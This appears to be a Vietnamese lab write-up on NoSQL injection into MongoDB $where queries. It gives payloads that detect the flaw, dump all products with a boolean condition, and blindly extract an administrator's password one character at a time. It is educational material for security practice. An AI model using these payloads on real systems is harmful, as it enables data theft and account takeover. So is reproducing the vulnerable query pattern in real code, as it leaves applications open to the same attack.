<H1 style="color:Red;text-align: center">LAP OS</H1>

## 📑 MỤC LỤC
- [1. Detecting NoSQL](#1-detecting-nosql)
- [2. NoSQL operator](#2-nosql-operator)
- [3. NoSQL Injection to extract data](#3-nosql-to-extract-data)

## **1. Detecting NoSQL**
Giả sử code phía server:
```js
db.collection('category').find({
  $where: "this.category == '" + input + "'"
});
```
1. **Check lỗ hổng**
**Payload:**
```text
Gifts'          <- Lỗi cú pháp JS => data ch đc valid
Gifts'+'        <- Hợp lệ vì this.category == 'Gifts'+''
```
Lưu ý: Bài này phải Encode payload URL

2. **Check Boolean để thay đổi response**
**Payload:**
```text
Gifts' && 0 && 'x         <- k hthi gì
Gifts' && 1 && 'x        <- hthi bthg
```
=> Nhập 1 Đk boolean luôn đúng để hthi all SP: `Gifts'||1||'`
## **2. NoSQL operator**

## **3. NoSQL to extract data**
Bài yêu cầu login Tk Administrator cho sẵn tk: wiener:peter

>Lưu ý: Encode URL các value 
1. **Xác định lỗ hổng** 
<p align="center">
  <img src="./image/bolean.png" width="600">
</p>

- Trả về Json -> dấu hiệu no sql?

Test thử **Payload**:
```text
wiener'             <- Lỗi
wiener'+'           <- Không lỗi
=> Có thể có lỗi 
```
2. **Chèn ĐK boolean để xem thay đổi response**
**Payload**:
```
user=administrator' && '1' ==  '1       <- Trả về user admin
user=administrator' && '1' ==  '2       <- Trả về not found user
```
=> Có response khác nhau cho ĐK true false

3. **Xác định length MK**
> Để truy cập tới thuộc tính password của object có các cách sau:
- this.password
- this.password.length: Tìm độ dài
- this.password.charCodeAt(0) == 97 /Hoặc
- this.password[0] == 'a': Để tìm phần tử thứ 0

**Payload**:
```text
user=<@urlencode>administrator'&&this.password.length==8&&'1'=='1</@urlencode>

-> Trả về admin -> MK 8 ký tự
```
4. **Tìm MK**
**Payload**:
```text
user=administrator'%26%26this.password[$0$] == '$a$' %26%26'1'=='1 
```
<p align="center">
  <img src="./image/bolean.png" width="600">
</p>

## **4. Operator injection to extract fields**